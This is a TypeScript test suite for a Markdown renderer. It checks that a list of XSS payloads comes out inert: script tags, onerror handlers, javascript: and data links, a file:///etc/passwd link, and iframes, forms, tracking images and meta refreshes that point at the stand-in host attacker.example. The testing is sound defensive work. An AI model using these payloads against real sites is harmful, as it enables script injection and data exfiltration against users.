import assert from 'node:assert/strict'
import test from 'node:test'
import { ProcessingError } from '../errors'
import { VIEWER_NO_CONTENT_MESSAGE } from './messages'
import { renderMarkdown } from './markdown'
import { assertInert, parseFragment, testWindow } from './test-dom'

/**
 * Markdown is the one format the reader may edit, which changes nothing about its
 * trust level: the source is untrusted input like any other. These tests cover the
 * payload set the security spec names for Markdown, plus the shapes a parser
 * setting could quietly re-enable.
 *
 * `html: false` means raw HTML is escaped and displayed as text rather than
 * dropped — the reader sees exactly what the file contained, and the browser sees
 * a text node.
 */

const window = testWindow()

function render(source: string) {
  return renderMarkdown(source, { window })
}

/** Payloads from the security spec §25, plus the adjacent shapes. */
const MARKDOWN_PAYLOADS: Array<[string, string]> = [
  ['script block', '<script>alert(document.domain)</script>'],
  ['img onerror', '<img src=x onerror=alert(document.domain)>'],
  ['javascript link', '[click](javascript:alert(document.domain))'],
  ['javascript link, mixed case', '[click](JaVaScRiPt:alert(1))'],
  ['javascript link, entity-encoded', '[click](java&#115;cript:alert(1))'],
  ['vbscript link', '[click](vbscript:msgbox(1))'],
  ['file link', '[click](file:///etc/passwd)'],
  ['data link', '[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)'],
  ['iframe', '<iframe src="https://attacker.example"></iframe>'],
  ['object', '<object data="https://attacker.example/x"></object>'],
  ['embed', '<embed src="https://attacker.example/x">'],
  ['svg onload', '<svg onload="alert(document.domain)"></svg>'],
  ['form', '<form action="https://attacker.example"><input name="x"></form>'],
  ['style element', '<style>@import url("https://attacker.example/x.css");</style>'],
  ['inline style', '<div style="background:url(https://attacker.example/p)">x</div>'],
  ['base tag', '<base href="https://attacker.example/">'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://attacker.example">'],
  ['remote tracking image', '![tracking](https://attacker.example/pixel)'],
  ['remote image with title', '![alt](https://attacker.example/p "t")'],
  ['svg image', '![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)'],
  ['html image with onerror', '![x](x.png)\n\n<img src=x onerror=alert(1)>'],
  ['autolink to a javascript URL', '<javascript:alert(1)>'],
  ['reference link to a javascript URL', '[click][ref]\n\n[ref]: javascript:alert(1)'],
  ['image reference to a remote URL', '![tracking][ref]\n\n[ref]: https://attacker.example/pixel'],
  ['html comment carrying a payload', '<!-- <script>alert(1)</script> -->'],
  ['script inside a code fence', '```html\n<script>alert(1)</script>\n```'],
  ['script inside a table cell', '| a |\n| --- |\n| <script>alert(1)</script> |'],
  ['script inside a heading', '# <script>alert(1)</script>'],
  ['script inside a blockquote', '> <script>alert(1)</script>'],
  ['script inside a list item', '- <script>alert(1)</script>'],
  ['iframe with a javascript URL', '<iframe src="javascript:alert(1)"></iframe>'],
]

for (const [label, payload] of MARKDOWN_PAYLOADS) {
  test(`neutralizes Markdown payload: ${label}`, () => {
    const { html } = render(payload)
    assertInert(html, label)
  })
}

test('raw HTML is shown as text, not silently dropped', () => {
  const { html } = render('<script>alert(1)</script>')
  const document = parseFragment(html)
  assert.equal(document.querySelectorAll('script').length, 0)
  assert.match(document.body.textContent ?? '', /<script>alert\(1\)<\/script>/)
})

test('a remote image becomes a placeholder and leaves no URL behind', () => {
  const { html } = render('![tracking](https://attacker.example/pixel)')
  assert.doesNotMatch(html, /attacker\.example/)
  assert.match(html, /dv-media-blocked/)
})

test('a safe raster data image survives', () => {
  const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
  const { html } = render(`![dot](${png})`)
  const document = parseFragment(html)
  assert.equal(document.querySelector('img')?.getAttribute('src'), png)
})

test('safe links are collected and handed to the parent page', () => {
  const { html, links } = render(
    '[one](https://example.com/a) and [two](http://example.com/b) and [bad](javascript:alert(1))',
  )
  assert.deepEqual(links, ['https://example.com/a', 'http://example.com/b'])
  assert.equal(parseFragment(html).querySelectorAll('a[href]').length, 0)
  // The refused target is still visible as text, so the reader can see it.
  assert.match(parseFragment(html).body.textContent ?? '', /javascript:alert\(1\)/)
})

test('bare URLs are not linkified, so no link exists that the author did not write', () => {
  const { links } = render('see https://example.com/a for details')
  assert.deepEqual(links, [])
})

test('keeps the structural subset a reader needs', () => {
  const { html } = render([
    '# Title',
    '',
    'A paragraph with **bold**, *italic* and `code`.',
    '',
    '- one',
    '- two',
    '',
    '1. first',
    '',
    '| h | h2 |',
    '| --- | --- |',
    '| a | b |',
    '',
    '> quoted',
    '',
    '```js',
    'const x = 1',
    '```',
    '',
    '- [x] done',
    '- [ ] todo',
  ].join('\n'))
  const document = parseFragment(html)
  assert.equal(document.querySelector('h1')?.textContent, 'Title')
  assert.equal(document.querySelector('strong')?.textContent, 'bold')
  assert.equal(document.querySelector('em')?.textContent, 'italic')
  assert.equal(document.querySelector('code')?.textContent, 'code')
  assert.equal(document.querySelectorAll('ul li').length, 4)
  assert.equal(document.querySelectorAll('ol li').length, 1)
  assert.equal(document.querySelectorAll('table th').length, 2)
  assert.equal(document.querySelector('blockquote')?.textContent?.trim(), 'quoted')
  assert.equal(document.querySelector('pre code')?.textContent?.trim(), 'const x = 1')
})

test('refuses a document with no previewable content', () => {
  assert.throws(
    () => render('   \n\n  '),
    (error: unknown) => error instanceof ProcessingError
      && error.code === 'invalid-input'
      && error.message === VIEWER_NO_CONTENT_MESSAGE,
  )
})
